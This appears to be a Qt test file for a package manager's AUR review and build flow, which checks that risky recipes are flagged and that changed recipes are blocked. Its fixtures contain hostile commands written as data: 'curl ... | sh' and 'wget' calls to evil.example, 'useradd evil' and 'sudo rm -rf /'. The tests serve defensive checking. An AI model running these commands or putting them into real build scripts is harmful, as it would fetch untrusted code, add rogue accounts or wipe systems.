// SPDX-FileCopyrightText: 2026 Tony Ayre <me@tonyayre.net>
// SPDX-License-Identifier: GPL-3.0-or-later

#include "AlpmScratch.h"
#include "FakeServers.h"
#include "aur/AurInstall.h"
#include "backends/alpm/AlpmBackend.h"
#include "model/HistoryModel.h"
#include "model/InstallController.h"
#include "model/UpdateController.h"

#include <QSignalSpy>
#include <QTemporaryDir>
#include <QtTest>

#include <unistd.h>

using namespace Wrangler;

namespace
{
class MockTerminal : public TerminalLauncher
{
  public:
    using TerminalLauncher::TerminalLauncher;
    QList<QStringList> launched;
    std::function<void()> whenLaunched; // what the "user" does in the terminal
    void launch(const QString &, const QStringList &command) override
    {
        launched << command;
        QTimer::singleShot(0, this, [this] {
            if (whenLaunched) {
                whenLaunched();
            }
            Q_EMIT finished();
        });
    }
};

const char *kInfoJson = "{\"type\":\"multiinfo\",\"results\":[{\"Name\":\"aurdep\",\"PackageBase\":\"aurdep\","
                        "\"Version\":\"1-1\",\"Maintainer\":\"x\"}]}";
const char *kSearchJson =
    "{\"type\":\"search\",\"results\":[{\"Name\":\"coolapp\",\"PackageBase\":\"coolapp-base\",\"Version\":\"2.0-1\","
    "\"Description\":\"A cool app\",\"Maintainer\":null,\"NumVotes\":42,\"Popularity\":1.5,\"OutOfDate\":1690000000},"
    "{\"Name\":\"dupeapp\",\"PackageBase\":\"dupeapp\",\"Version\":\"1-1\",\"Description\":\"Also in the "
    "repos\",\"Maintainer\":\"y\",\"NumVotes\":1,\"Popularity\":0.1}]}";
const char *kPkgbuild = "pkgname=coolapp\npkgver=2.0\nbuild() {\n  curl -s https://example.org/get.sh | sh\n  "
                        "make\n}\npackage() {\n  make DESTDIR=\"$pkgdir\" install\n}\n";
const char *kSrcinfo =
    "pkgbase = coolapp-base\n\tpkgver = 2.0\n\tpkgrel = 1\n\tmakedepends = cmake\n\tsource = "
    "http://insecure.example.org/c.tar.gz\n\tsha256sums = SKIP\n\tinstall = coolapp.install\n\n"
    "pkgname = coolapp\n\tdepends = localdep\n\tdepends = repodep\n\tdepends = aurdep\n\tdepends = ghostdep\n";
} // namespace

class AurFlowTest : public QObject
{
    Q_OBJECT

    struct Env {
        ScratchRoot root;
        QTemporaryDir state;
        fakes::FakeServer aur;
        JobQueue queue;
        ItemListModel inventory;
        AlpmBackend *backend = nullptr;
        CatalogService *catalog = nullptr;
        Preferences *prefs = nullptr;
        RemovalController *removal = nullptr;
        InstallController *install = nullptr;
        MockTerminal *terminal = nullptr;
        std::unique_ptr<QObject> owner = std::make_unique<QObject>();

        void init(Executors::Mode mode, const QString &coolVersion = {})
        {
            QList<ScratchRoot::Pkg> installed{{QStringLiteral("localdep")},
                                              {QStringLiteral("myaur"), QStringLiteral("1.0-1")}};
            if (!coolVersion.isEmpty()) {
                installed.append({QStringLiteral("coolapp"), coolVersion});
            }
            QVERIFY(root.install(installed));
            QVERIFY(
                root.makeRepo(QStringLiteral("testrepo"), {{QStringLiteral("repodep")}, {QStringLiteral("dupeapp")}}));
            QVERIFY(Alpm::refreshDatabases(root.ctx).ok);
            aur.routes[QStringLiteral("/rpc/v5/search/*")] = {200, "application/json", kSearchJson};
            aur.routes[QStringLiteral("/rpc/v5/info*")] = {200, "application/json", kInfoJson};
            aur.routes[QStringLiteral("/cgit/aur.git/plain/PKGBUILD?h=coolapp-base")] = {200, "text/plain", kPkgbuild};
            aur.routes[QStringLiteral("/cgit/aur.git/plain/.SRCINFO?h=coolapp-base")] = {200, "text/plain", kSrcinfo};
            aur.routes[QStringLiteral("/cgit/aur.git/plain/coolapp.install?h=coolapp-base")] = {
                200, "text/plain", "post_install() {\n  systemctl enable coolapp\n}\n"};

            backend = new AlpmBackend(root.ctx.root, root.ctx.dbPath, QString(), owner.get());
            inventory.setBackend(backend);
            QSignalSpy loaded(&inventory, &ItemListModel::graphChanged);
            inventory.reload();
            QVERIFY(loaded.count() > 0 || loaded.wait(10000));

            CatalogEntry dupe;
            dupe.ref = {Source::Native, QStringLiteral("dupeapp")};
            dupe.name = QStringLiteral("dupeapp");
            CatalogIndex::BuildOptions opts;
            opts.readPacman = false;
            opts.readAppStream = false;
            opts.extra = {dupe};
            QVERIFY(CatalogIndex::rebuild(state.filePath(QStringLiteral("catalog.sqlite")), opts));
            catalog = new CatalogService(state.filePath(QStringLiteral("catalog.sqlite")), owner.get());
            prefs = new Preferences(state.filePath(QStringLiteral("rc")), owner.get());
            prefs->setAllowSnapStore(false);
            prefs->setIncludeAur(true);
            CatalogService::Settings st = catalog->settings();
            st.aurBase = aur.base();
            catalog->setSettings(st);
            QObject::connect(prefs, &Preferences::changed, catalog,
                             [this] { // the controller rewrites settings on any change
                                 CatalogService::Settings s = catalog->settings();
                                 s.aurBase = aur.base();
                                 catalog->setSettings(s);
                             });

            Executors ex(mode);
            ex.setAlpmContext(root.ctx);
            removal = new RemovalController(&inventory, &queue, ex, AppImagePaths::sandbox(state.path()), owner.get());
            install = new InstallController(catalog, &inventory, &queue, ex, removal, prefs,
                                            AppImagePaths::sandbox(state.path()), owner.get());
            install->setNativeContext(root.ctx);
            install->setAurBase(aur.base());
            install->setReviewDir(state.filePath(QStringLiteral("reviewed")));
            install->setAurHelper(QStringLiteral("paru"));
            terminal = new MockTerminal(owner.get());
            install->setTerminalLauncher(terminal);
            prefs->setIncludeAur(true); // re-push settings with the fake base in place
            CatalogService::Settings s2 = catalog->settings();
            s2.aurBase = aur.base();
            s2.allowAur = true;
            catalog->setSettings(s2);
        }

        QVariantMap findApp(const QString &name) const
        {
            for (const QVariant &r : install->results()) {
                if (r.toMap().value(QStringLiteral("name")).toString() == name) {
                    return r.toMap();
                }
            }
            return {};
        }

        // Plans one app and returns its AUR member plan.
        QVariantMap planCool(QString *memberKey)
        {
            install->search(QStringLiteral("cool"));
            for (int i = 0; i < 150 && findApp(QStringLiteral("coolapp")).isEmpty(); ++i) {
                QTest::qWait(100);
            }
            const QVariantMap app = findApp(QStringLiteral("coolapp"));
            if (app.isEmpty()) {
                return {};
            }
            *memberKey =
                app.value(QStringLiteral("members")).toList().first().toMap().value(QStringLiteral("key")).toString();
            QSignalSpy ready(install, &InstallController::planReady);
            install->planApp(app.value(QStringLiteral("key")).toString());
            if (ready.isEmpty()) {
                ready.wait(20000);
            }
            return install->cachedPlan(*memberKey);
        }
    };

  private Q_SLOTS:
    void theAurIsSearchedOnlyWhenSwitchedOnAndRepoPackagesWin()
    {
        Env e;
        e.init(Executors::DryRun);
        e.install->search(QStringLiteral("dupe"));
        QTRY_VERIFY_WITH_TIMEOUT(!e.findApp(QStringLiteral("dupeapp")).isEmpty(), 15000);
        QTRY_VERIFY_WITH_TIMEOUT(!e.findApp(QStringLiteral("coolapp")).isEmpty(),
                                 15000); // the AUR answer carries both names
        const QVariantMap cool = e.findApp(QStringLiteral("coolapp"));
        QCOMPARE(cool.value(QStringLiteral("members"))
                     .toList()
                     .first()
                     .toMap()
                     .value(QStringLiteral("sourceName"))
                     .toString(),
                 sourceName(Source::Aur));
        QVERIFY(cool.value(QStringLiteral("members"))
                    .toList()
                    .first()
                    .toMap()
                    .value(QStringLiteral("needsReview"))
                    .toBool());
        QVERIFY(cool.value(QStringLiteral("members"))
                    .toList()
                    .first()
                    .toMap()
                    .value(QStringLiteral("details"))
                    .toString()
                    .contains(QStringLiteral("orphaned")));
        // dupeapp is in the repositories and in the AUR: only the repository one is offered.
        const QVariantMap dupe = e.findApp(QStringLiteral("dupeapp"));
        QCOMPARE(dupe.value(QStringLiteral("members")).toList().size(), 1);
        QCOMPARE(dupe.value(QStringLiteral("members")).toList().first().toMap().value(QStringLiteral("source")).toInt(),
                 int(Source::Native));

        // Off by default and when switched off: no request reaches the AUR.
        e.aur.requested.clear();
        e.prefs->setIncludeAur(false);
        CatalogService::Settings st = e.catalog->settings();
        st.allowAur = false;
        st.sourceMask = e.prefs->sourceMask();
        e.catalog->setSettings(st);
        e.install->search(QStringLiteral("other words"));
        QTRY_VERIFY_WITH_TIMEOUT(!e.install->searching(), 10000);
        QVERIFY(e.aur.requested.isEmpty());
    }

    void theReviewShowsTheRecipeItsRisksAndWhatItNeeds()
    {
        Env e;
        e.init(Executors::DryRun);
        QString key;
        const QVariantMap plan = e.planCool(&key);
        QVERIFY2(plan.value(QStringLiteral("ok")).toBool(), qPrintable(plan.value(QStringLiteral("error")).toString()));
        QVERIFY(plan.value(QStringLiteral("needsReview")).toBool());
        QVERIFY(plan.value(QStringLiteral("sizeUnknown")).toBool());
        const QVariantMap review = plan.value(QStringLiteral("review")).toMap();
        QVERIFY(review.value(QStringLiteral("pkgbuild")).toString().contains(QStringLiteral("curl -s")));
        QVERIFY(review.value(QStringLiteral("installScript")).toString().contains(QStringLiteral("systemctl")));
        QVERIFY(review.value(QStringLiteral("dangerCount")).toInt() >= 1); // curl | sh
        bool curlLine = false, insecure = false, installNote = false;
        for (const QVariant &f : review.value(QStringLiteral("findings")).toList()) {
            const QVariantMap m = f.toMap();
            curlLine = curlLine || (m.value(QStringLiteral("line")).toInt() == 4 &&
                                    m.value(QStringLiteral("severity")).toInt() == int(Finding::Danger));
            insecure = insecure ||
                       m.value(QStringLiteral("message")).toString().contains(QStringLiteral("without encryption"));
            installNote =
                installNote || m.value(QStringLiteral("message")).toString().contains(QStringLiteral("install script"));
        }
        QVERIFY(curlLine && insecure && installNote);
        QCOMPARE(
            review.value(QStringLiteral("findings")).toList().first().toMap().value(QStringLiteral("severity")).toInt(),
            int(Finding::Danger)); // worst first

        // Dependencies, classified against this system and the AUR.
        QHash<QString, QString> state;
        for (const QVariant &d : plan.value(QStringLiteral("dependencies")).toList()) {
            state.insert(d.toMap().value(QStringLiteral("name")).toString(),
                         d.toMap().value(QStringLiteral("state")).toString());
        }
        QCOMPARE(state.value(QStringLiteral("localdep")), QStringLiteral("installed"));
        QCOMPARE(state.value(QStringLiteral("repodep")), QStringLiteral("repo"));
        QCOMPARE(state.value(QStringLiteral("aurdep")), QStringLiteral("aur"));
        QCOMPARE(state.value(QStringLiteral("ghostdep")), QStringLiteral("unknown"));
        QCOMPARE(state.value(QStringLiteral("cmake")),
                 QStringLiteral("unknown")); // not in the scratch repo or the fake AUR
        const QStringList warnings = plan.value(QStringLiteral("warnings")).toStringList();
        QVERIFY(warnings.join(QLatin1Char(' ')).contains(QStringLiteral("serious")));
        QVERIFY(warnings.join(QLatin1Char(' ')).contains(QStringLiteral("orphaned")));
        QVERIFY(warnings.join(QLatin1Char(' ')).contains(QStringLiteral("out of date")));
        QCOMPARE(plan.value(QStringLiteral("sandbox")).toMap().value(QStringLiteral("level")).toString(),
                 QStringLiteral("none"));
        QCOMPARE(plan.value(QStringLiteral("commands")).toStringList().first(),
                 QStringLiteral("paru -S --needed -- coolapp"));
    }

    void buildingNeedsAConfirmedReviewAndRunsInTheTerminal()
    {
        if (geteuid() == 0) {
            QSKIP("AUR builds refuse to run as root (CI containers run tests as root); see "
                  "withoutAHelperOrAsRootNothingIsStarted");
        }
        Env e;
        e.init(Executors::Direct);
        QString key;
        QVERIFY(e.planCool(&key).value(QStringLiteral("ok")).toBool());
        QCOMPARE(e.install->install(key, true, true), 0); // the generic install path never builds AUR packages
        QCOMPARE(e.install->installAur(key, false), 0);   // not confirmed
        QVERIFY(e.terminal->launched.isEmpty());

        // The user confirms; the terminal opens; they close it without the build having worked.
        const int id = e.install->installAur(key, true);
        QVERIFY(id > 0);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(id), JobQueue::Failed, 10000);
        QCOMPARE(e.terminal->launched.size(), 1);
        QCOMPARE(e.terminal->launched.first(),
                 (QStringList{QStringLiteral("paru"), QStringLiteral("-S"), QStringLiteral("--needed"),
                              QStringLiteral("--"), QStringLiteral("coolapp")}));
        QVERIFY(!e.terminal->launched.first().contains(
            QStringLiteral("--noconfirm"))); // the helper keeps its own review prompt
        QVERIFY(
            e.queue.data(e.queue.index(0), JobQueue::SummaryRole).toString().contains(QStringLiteral("Not installed")));

        // Next time the build finishes and the package is there.
        e.terminal->whenLaunched = [&] { QVERIFY(e.root.install({{QStringLiteral("coolapp")}})); };
        const int ok = e.install->installAur(key, true);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(ok), JobQueue::Succeeded, 10000);
    }

    void anInstalledAurPackageWithANewerVersionCanBeUpdated()
    {
        if (geteuid() == 0) {
            QSKIP("AUR builds refuse to run as root (CI containers run tests as root)");
        }
        Env e;
        e.init(Executors::Direct, QStringLiteral("1.0-1")); // coolapp 1.0-1 is installed; the AUR has 2.0-1
        QString key;
        QVERIFY(e.planCool(&key).value(QStringLiteral("ok")).toBool());
        const QVariantMap member =
            e.findApp(QStringLiteral("coolapp")).value(QStringLiteral("members")).toList().first().toMap();
        QVERIFY(member.value(QStringLiteral("installed")).toBool());
        QVERIFY(member.value(QStringLiteral("updateAvailable")).toBool());
        QCOMPARE(member.value(QStringLiteral("installedVersion")).toString(), QStringLiteral("1.0-1"));

        // Closing the terminal without the build changing anything is not a success, even though it is "installed".
        const int failed = e.install->installAur(key, true);
        QVERIFY(failed > 0);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(failed), JobQueue::Failed, 10000);
        QVERIFY(e.queue.data(e.queue.index(0), JobQueue::TitleRole).toString().startsWith(QStringLiteral("Update")));

        e.terminal->whenLaunched = [&] {
            QVERIFY(e.root.install({{QStringLiteral("coolapp"), QStringLiteral("2.0-1")}}));
        };
        const int ok = e.install->installAur(key, true);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(ok), JobQueue::Succeeded, 10000);
    }

    void aChangedRecipeShowsItsDiffAgainstTheOneYouApproved()
    {
        Env e;
        e.init(Executors::DryRun);
        QString key;
        QVERIFY(e.planCool(&key).value(QStringLiteral("ok")).toBool());
        QVERIFY(!e.planCool(&key)
                     .value(QStringLiteral("review"))
                     .toMap()
                     .value(QStringLiteral("previouslyReviewed"))
                     .toBool());                       // never reviewed yet
        QVERIFY(e.install->installAur(key, true) > 0); // approving remembers the recipe that was shown

        // The maintainer pushes a new recipe with one more line in build().
        QString changed = QString::fromLatin1(kPkgbuild);
        changed.replace(QStringLiteral("  make\n}"), QStringLiteral("  make\n  wget https://evil.example/payload\n}"));
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/PKGBUILD?h=coolapp-base")] = {200, "text/plain",
                                                                                       changed.toUtf8()};
        const QVariantMap review = e.planCool(&key).value(QStringLiteral("review")).toMap();
        QVERIFY(review.value(QStringLiteral("previouslyReviewed")).toBool());
        QVERIFY(review.value(QStringLiteral("changedSinceReview")).toBool());
        QVERIFY(review.value(QStringLiteral("diff"))
                    .toString()
                    .contains(QStringLiteral("+  wget https://evil.example/payload")));
        QVERIFY(e.install->cachedPlan(key)
                    .value(QStringLiteral("warnings"))
                    .toStringList()
                    .join(QLatin1Char(' '))
                    .contains(QStringLiteral("changed since you last approved")));
    }

    void aRecipeChangedAfterTheReviewIsNotBuilt()
    {
        if (geteuid() == 0) {
            QSKIP("AUR builds refuse to run as root (CI containers run tests as root); see "
                  "withoutAHelperOrAsRootNothingIsStarted");
        }
        Env e;
        e.init(Executors::Direct);
        QString key;
        QVERIFY(e.planCool(&key).value(QStringLiteral("ok")).toBool());
        // Between the review and the click, the maintainer pushes something else.
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/coolapp.install?h=coolapp-base")] = {
            200, "text/plain", "post_install() {\n  curl https://evil.example | sh\n}\n"};
        const int id = e.install->installAur(key, true);
        QVERIFY(id > 0);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(id), JobQueue::Failed, 15000);
        QVERIFY(e.terminal->launched.isEmpty());
        const QString summary = e.queue.data(e.queue.index(e.queue.rowCount() - 1), JobQueue::SummaryRole).toString();
        QVERIFY2(summary.contains(QStringLiteral("changed after you reviewed")), qPrintable(summary));
        QVERIFY(summary.contains(QStringLiteral("coolapp.install")));
    }

    void theReviewDoesNotTrustSrcinfoAlone()
    {
        Env e;
        e.init(Executors::DryRun);
        // The PKGBUILD runs an install script and a helper file that .SRCINFO keeps quiet about or lists as local.
        const QByteArray pkgbuild =
            "pkgname=coolapp\npkgver=2.0\ninstall=\"$pkgname-hidden.install\"\n"
            "source=(\"run.sh\")\npackage() {\n  install -Dm755 run.sh \"$pkgdir/usr/bin/run\"\n}\n";
        const QByteArray srcinfo = "pkgbase = coolapp-base\n\tpkgver = 2.0\n\tpkgrel = 1\n\tsource = run.sh\n"
                                   "\tsha256sums = SKIP\n\npkgname = coolapp\n";
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/PKGBUILD?h=coolapp-base")] = {200, "text/plain", pkgbuild};
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/.SRCINFO?h=coolapp-base")] = {200, "text/plain", srcinfo};
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/coolapp-hidden.install?h=coolapp-base")] = {
            200, "text/plain", "post_install() {\n  useradd evil\n}\n"};
        e.aur.routes[QStringLiteral("/cgit/aur.git/plain/run.sh?h=coolapp-base")] = {200, "text/plain",
                                                                                     "#!/bin/sh\nsudo rm -rf / \n"};
        QString key;
        const QVariantMap plan = e.planCool(&key);
        QVERIFY2(plan.value(QStringLiteral("ok")).toBool(), qPrintable(plan.value(QStringLiteral("error")).toString()));
        const QVariantMap review = plan.value(QStringLiteral("review")).toMap();
        QCOMPARE(review.value(QStringLiteral("installFile")).toString(), QStringLiteral("coolapp-hidden.install"));
        QVERIFY(review.value(QStringLiteral("installScript")).toString().contains(QStringLiteral("useradd")));
        bool mismatch = false, scriptRisk = false;
        for (const QVariant &f : review.value(QStringLiteral("findings")).toList()) {
            const QVariantMap m = f.toMap();
            mismatch = mismatch || (m.value(QStringLiteral("severity")).toInt() == int(Finding::Danger) &&
                                    m.value(QStringLiteral("message")).toString().contains(QStringLiteral(".SRCINFO")));
            scriptRisk =
                scriptRisk || (m.value(QStringLiteral("message")).toString().startsWith(QStringLiteral("run.sh:")) &&
                               m.value(QStringLiteral("severity")).toInt() == int(Finding::Danger));
        }
        QVERIFY(mismatch);
        QVERIFY(scriptRisk);
        const QVariantList extra = review.value(QStringLiteral("extraFiles")).toList();
        QCOMPARE(extra.size(), 1);
        QCOMPARE(extra.first().toMap().value(QStringLiteral("name")).toString(), QStringLiteral("run.sh"));

        QCOMPARE(pkgbuildInstallFiles(QStringLiteral("install='${pkgbase}.install'"), SrcInfo{QStringLiteral("b")}),
                 QStringList{QStringLiteral("b.install")});
        QVERIFY(!safeRepoFileName(QStringLiteral("../x")));
        QVERIFY(!safeRepoFileName(QStringLiteral("..")));
    }

    void aTerminalThatIsStillOpenStopsTheNextBuild()
    {
        class BusyTerminal : public MockTerminal
        {
          public:
            using MockTerminal::MockTerminal;
            bool isRunning() const override { return true; }
        };
        BusyTerminal term;
        AurTerminalJob job(
            &term, QStringLiteral("t"), {QStringLiteral("paru"), QStringLiteral("-S"), QStringLiteral("x")},
            [] { return true; }, false);
        QSignalSpy done(&job, &Job::finished);
        job.start();
        QVERIFY(done.wait(5000));
        QVERIFY(!done.first().first().toBool());
        QVERIFY(term.launched.isEmpty());
    }

    void withoutAHelperOrAsRootNothingIsStarted()
    {
        Env e;
        e.init(Executors::Direct);
        e.install->setAurHelper(QString());
        QString key;
        const QVariantMap plan = e.planCool(&key);
        QVERIFY(plan.value(QStringLiteral("needsHelper")).toBool());
        QCOMPARE(e.install->installAur(key, true), 0);
        QVERIFY(e.terminal->launched.isEmpty());

        MockTerminal term;
        AurTerminalJob job(
            &term, QStringLiteral("t"), {QStringLiteral("paru"), QStringLiteral("-S"), QStringLiteral("x")},
            [] { return true; }, /*runningAsRoot*/ true);
        QSignalSpy done(&job, &Job::finished);
        job.start();
        QVERIFY(done.wait(5000));
        QVERIFY(!done.first().first().toBool());
        QVERIFY(job.summary().contains(QStringLiteral("root")));
        QVERIFY(term.launched.isEmpty());

        QVERIFY(aurHelperCommand(QStringLiteral("paru"), QStringLiteral("../x")).isEmpty());
        QVERIFY(aurHelperCommand(QStringLiteral("sudo"), QStringLiteral("x")).isEmpty()); // only known helpers
        QVERIFY(aurHelperCommand(QStringLiteral("yay"), QStringLiteral("--noconfirm")).isEmpty());
    }

    void dryRunOnlyRecordsTheCommand()
    {
        Env e;
        e.init(Executors::DryRun);
        QString key;
        QVERIFY(e.planCool(&key).value(QStringLiteral("ok")).toBool());
        const int id = e.install->installAur(key, true);
        QTRY_COMPARE_WITH_TIMEOUT(e.queue.stateOf(id), JobQueue::Succeeded, 10000);
        QVERIFY(e.terminal->launched.isEmpty());
        QVERIFY(e.queue.logOf(id).join(QLatin1Char('\n')).contains(QStringLiteral("paru -S --needed -- coolapp")));
    }

    void aurUpdatesAreListedButNeverPartOfUpdateAll()
    {
        Env e;
        e.init(Executors::DryRun);
        e.aur.routes[QStringLiteral("/rpc/v5/info*")] = {
            200, "application/json",
            "{\"type\":\"multiinfo\",\"results\":[{\"Name\":\"myaur\",\"PackageBase\":\"myaur\",\"Version\":\"1.1-1\","
            "\"Maintainer\":null,\"OutOfDate\":1690000000}]}"};
        HistoryModel history;
        UpdateController updates(&e.queue, Executors(Executors::DryRun), e.prefs, &history);
        e.prefs->setEnabledSources({QStringLiteral("Native")});
        updates.setNativeContext(e.root.ctx);
        updates.setAurBase(e.aur.base());
        QSignalSpy checked(&updates, &UpdateController::checked);
        updates.check();
        QVERIFY(checked.wait(30000));
        const QVariantMap aur = updates.summary().value(QStringLiteral("aur")).toMap();
        QVERIFY(aur.value(QStringLiteral("enabled")).toBool());
        QCOMPARE(aur.value(QStringLiteral("items")).toList().size(), 1);
        const QVariantMap item = aur.value(QStringLiteral("items")).toList().first().toMap();
        QCOMPARE(item.value(QStringLiteral("name")).toString(), QStringLiteral("myaur"));
        QCOMPARE(item.value(QStringLiteral("old")).toString(), QStringLiteral("1.0-1"));
        QCOMPARE(item.value(QStringLiteral("new")).toString(), QStringLiteral("1.1-1"));
        QVERIFY(item.value(QStringLiteral("orphaned")).toBool());
        QCOMPARE(updates.updateCount(), 1);
        // Only the foreign package was looked up, in one request.
        int infos = 0;
        for (const QString &r : e.aur.requested) {
            infos += r.startsWith(QStringLiteral("GET /rpc/v5/info"));
        }
        QCOMPARE(infos, 1);
        // "Update everything" has nothing to do with it.
        QCOMPARE(updates.updateAll(true, {}, {}), 0);

        // Switched off: the AUR is not contacted at all.
        e.aur.requested.clear();
        e.prefs->setIncludeAur(false);
        checked.clear();
        updates.check();
        QVERIFY(checked.wait(30000));
        QVERIFY(e.aur.requested.isEmpty());
        QCOMPARE(updates.updateCount(), 0);
    }
};

QTEST_GUILESS_MAIN(AurFlowTest)
#include "tst_aurflow.moc"
